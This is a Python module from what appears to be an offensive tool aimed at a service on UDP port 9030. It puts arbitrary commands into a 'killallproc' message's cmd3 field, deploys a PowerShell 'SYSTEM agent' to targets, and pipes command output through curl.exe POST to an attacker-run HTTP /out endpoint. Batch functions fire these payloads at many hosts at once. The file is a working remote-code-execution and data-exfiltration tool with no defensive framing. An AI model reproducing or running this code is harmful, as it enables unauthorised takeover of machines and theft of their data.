# -*- coding: utf-8 -*-
"""MMPC UDP 9030：命令发送、批量、单命令回传、SYSTEM Agent 投放与操作。"""
from __future__ import annotations

import base64
import concurrent.futures
import json
import os
import socket
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

MAX_PAYLOAD = 1023
UDP_PORT = 9030
CHUNK = 49152
UP_CHUNK = 3072

# --------------------------------------------------------------------------
# 报文构造
# --------------------------------------------------------------------------
def build_payload(cmd, values):
    """按目录定义生成 dict（type 在首位；broadcast 类字段转 int）。"""
    obj = {"type": cmd["type"]}
    for name, _default, _hint, required in cmd["fields"]:
        raw = (values.get(name) or "").strip()
        if not raw:
            if required:
                raise ValueError("字段 %s 为必填" % name)
            continue
        if name in ("broadcast",):
            try:
                obj[name] = int(raw, 0)
            except ValueError:
                raise ValueError("字段 %s 需要整数，得到 %r" % (name, raw))
        else:
            obj[name] = raw
    return obj


def serialize(obj):
    return json.dumps(obj, separators=(",", ":"), ensure_ascii=False)


def payload_bytes(obj):
    return serialize(obj).encode("utf-8")


def check_payload(obj):
    data = payload_bytes(obj)
    if not data:
        return False, 0, "空报文"
    if len(data) > MAX_PAYLOAD:
        return False, len(data), "报文 %d 字节，超过上限 %d（服务端会丢弃）" % (len(data), MAX_PAYLOAD)
    return True, len(data), "ok"


def send_one(host, port, obj, timeout=1.5, want_reply=False, drain=True,
             grace=0.05):
    data = payload_bytes(obj)
    res = {"host": host, "port": int(port), "payload": serialize(obj),
           "bytes": len(data), "sent": False, "replies": [], "error": ""}
    if len(data) > MAX_PAYLOAD:
        res["error"] = "payload too large (%d > %d)" % (len(data), MAX_PAYLOAD)
        return res
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        sock.settimeout(timeout)
        sock.sendto(data, (host, int(port)))
        res["sent"] = True
        if want_reply:
            deadline = time.time() + timeout
            while True:
                remain = deadline - time.time()
                if remain <= 0:
                    break
                if res["replies"] and not drain:
                    # 已拿到首个回包：只再留一个很短窗口收重复包，不再空等到超时
                    remain = min(remain, grace)
                    if remain <= 0.001:
                        break
                sock.settimeout(max(0.01, remain))
                try:
                    blob, src = sock.recvfrom(4096)
                except socket.timeout:
                    break
                except OSError as exc:
                    res["error"] = "recv: %s" % exc
                    break
                res["replies"].append({"from": "%s:%d" % (src[0], src[1]),
                                       "text": blob.decode("utf-8", "replace")[:512],
                                       "hex": blob[:64].hex()})
                if len(res["replies"]) >= 8:
                    break
    except OSError as exc:
        res["error"] = "send: %s" % exc
    finally:
        try:
            sock.close()
        except OSError:
            pass
    return res


def send_targets(targets, obj, timeout=1.5, want_reply=False, port=UDP_PORT):
    """对一组目标逐个发送同一报文；返回 [(host, result), ...]。"""
    return [(t, send_one(t, port, obj, timeout, want_reply)) for t in targets]



# --------------------------------------------------------------------------
# Agent 通道：实现在 services/agent.py（本模块仅做兼容导出 + UDP 投放）
# --------------------------------------------------------------------------
from .agent import (AGENT_PS, Agent, AgentError, AgentListener, AgentSession,  # noqa: F401,E402
                    ExfilServer, ScriptServer, build_agent_cmd3, build_agent_script,
                    free_port, natural_size, pick_ports, remote_join, remote_parent,
                    split_path, ticks_to_str)


def deploy_agent_cmd3(host, cmd3, port=UDP_PORT, timeout=1.5):
    """把任意启动命令（PowerShell 或 Python 版）用 killallproc 投到目标。"""
    res = send_one(host, port, json.loads(killallproc_payload(cmd3).decode("utf-8")),
                   timeout=timeout)
    res["cmd3"] = cmd3
    return res


def deploy_agent_udp(host, http_host, http_port, port=UDP_PORT, timeout=1.5):
    """兼容入口：PowerShell 版启动命令。"""
    return deploy_agent_cmd3(host, build_agent_cmd3(http_host, http_port),
                             port=port, timeout=timeout)



def killallproc_payload(cmd3):
    return json.dumps({"type": "killallproc", "cmd1": "", "cmd3": cmd3},
                      separators=(",", ":"), ensure_ascii=False).encode("utf-8")


def build_single_cmd3(cmd, http_host=None, http_port=8080, tag=None,
                      timeout=20, exfil="http"):
    cmd = (cmd or "").strip()
    if not cmd:
        raise ValueError("empty command")
    if exfil == "none":
        return cmd + " & exit"
    if not http_host:
        raise ValueError("http exfil needs a host")
    url = "http://%s:%s/out" % (http_host, http_port)
    if tag is not None:
        url += "?t=%s" % tag
    return ('%s 2>&1 | curl.exe -s --max-time %d -H "Content-Type: text/plain" '
            '-X POST --data-binary @- "%s" & exit' % (cmd, int(timeout), url))


def build_single_payload(cmd, http_host=None, http_port=8080, tag=None,
                         timeout=20, exfil="http"):
    cmd3 = build_single_cmd3(cmd, http_host, http_port, tag, timeout, exfil)
    payload = killallproc_payload(cmd3)
    if len(payload) > MAX_PAYLOAD:
        raise ValueError("单命令载荷 %d B 超过 9030 上限 %d B" % (len(payload), MAX_PAYLOAD))
    return payload, cmd3



def run_preset(preset, host, port=UDP_PORT, timeout=1.5, gap=None,
               stop_event=None, on_step=None):
    """按预设顺序向一个目标发送；返回 [(step, result), ...]。

    GUI 与 CLI 共用；步骤中的字段（如 cmd3）由 build_payload 校验。
    """
    from ..catalog import mmpc9030 as CAT
    results = []
    steps = preset["steps"]
    step_gap = preset.get("gap", 0.25) if gap is None else gap
    for idx, step in enumerate(steps):
        if stop_event is not None and stop_event.is_set():
            break
        cmd = CAT.get(step["type"])
        if cmd is None:
            raise ValueError("预设步骤引用了未知命令: %s" % step["type"])
        values = dict((k, v) for k, v in step.items() if k != "type")
        obj = build_payload(cmd, values)
        res = send_one(host, port, obj, timeout=timeout,
                       want_reply=bool(cmd.get("replies")), drain=False)
        results.append((step, res))
        if on_step is not None:
            on_step(idx, step, res)
        if idx + 1 < len(steps):
            if stop_event is not None:
                if stop_event.wait(step_gap):
                    break
            else:
                time.sleep(step_gap)
    return results


# --------------------------------------------------------------------------
# 并发批量发送（只并发"主机之间"，同一主机内的报文顺序由调用方保证）
# --------------------------------------------------------------------------
BATCH_WORKERS = 16


def send_many(targets, obj, port=UDP_PORT, timeout=1.5, want_reply=False,
              workers=BATCH_WORKERS, stop_event=None, on_result=None, gap=0.0,
              on_progress=None, drain=True):
    """并发向多个目标发送同一报文。

    返回 [(host, result), ...]，顺序与输入 targets 一致；被 stop_event 打断时
    只包含已完成的目标。on_result(host, res, index) 会在工作线程里被调用，
    GUI 侧需自行切回主线程。
    """
    hosts = list(targets)
    total = len(hosts)
    if not total:
        return []
    want_workers = max(1, int(workers or 1))
    results = [None] * total
    done = {"n": 0}
    lock = threading.Lock()

    def work(index):
        if stop_event is not None and stop_event.is_set():
            return
        host = hosts[index]
        res = send_one(host, port, obj, timeout=timeout, want_reply=want_reply,
                       drain=drain)
        results[index] = (host, res)
        with lock:
            done["n"] += 1
            n = done["n"]
        if on_result is not None:
            try:
                on_result(host, res, index)
            except Exception:                                     # noqa: BLE001
                pass
        if on_progress is not None:
            try:
                on_progress(n, total)
            except Exception:                                     # noqa: BLE001
                pass
        if gap:
            time.sleep(gap)

    if want_workers == 1 or total == 1:
        for i in range(total):
            work(i)
    else:
        with concurrent.futures.ThreadPoolExecutor(
                max_workers=min(want_workers, total)) as pool:
            list(pool.map(work, range(total)))
    return [r for r in results if r is not None]


def run_preset_many(preset, targets, port=UDP_PORT, timeout=1.5, gap=None,
                    workers=BATCH_WORKERS, stop_event=None, on_step=None,
                    on_host_done=None, on_progress=None):
    """并发按预设向多个目标发送；同一目标内步骤严格按序。

    on_step(host, idx, step, res) 在工作线程里被调用；返回 [(host, rows), ...]，
    顺序与输入一致（被停止时只含已完成主机）。
    """
    from ..catalog import mmpc9030 as CAT

    hosts = list(targets)
    total = len(hosts)
    if not total:
        return []
    want_workers = max(1, int(workers or 1))
    collected = {}
    done = {"n": 0}
    lock = threading.Lock()

    def work(host):
        if stop_event is not None and stop_event.is_set():
            return

        def step_hook(idx, step, res, _host=host):
            if on_step is not None:
                try:
                    on_step(_host, idx, step, res)
                except Exception:                                 # noqa: BLE001
                    pass

        rows = run_preset(preset, host, port=port, timeout=timeout, gap=gap,
                          stop_event=stop_event, on_step=step_hook)
        with lock:
            collected[host] = rows
            done["n"] += 1
            n = done["n"]
        if on_host_done is not None:
            try:
                on_host_done(host, rows)
            except Exception:                                     # noqa: BLE001
                pass
        if on_progress is not None:
            try:
                on_progress(n, total)
            except Exception:                                     # noqa: BLE001
                pass

    if want_workers == 1 or total == 1:
        for host in hosts:
            work(host)
    else:
        with concurrent.futures.ThreadPoolExecutor(
                max_workers=min(want_workers, total)) as pool:
            list(pool.map(work, hosts))
    return [(h, collected[h]) for h in hosts if h in collected]
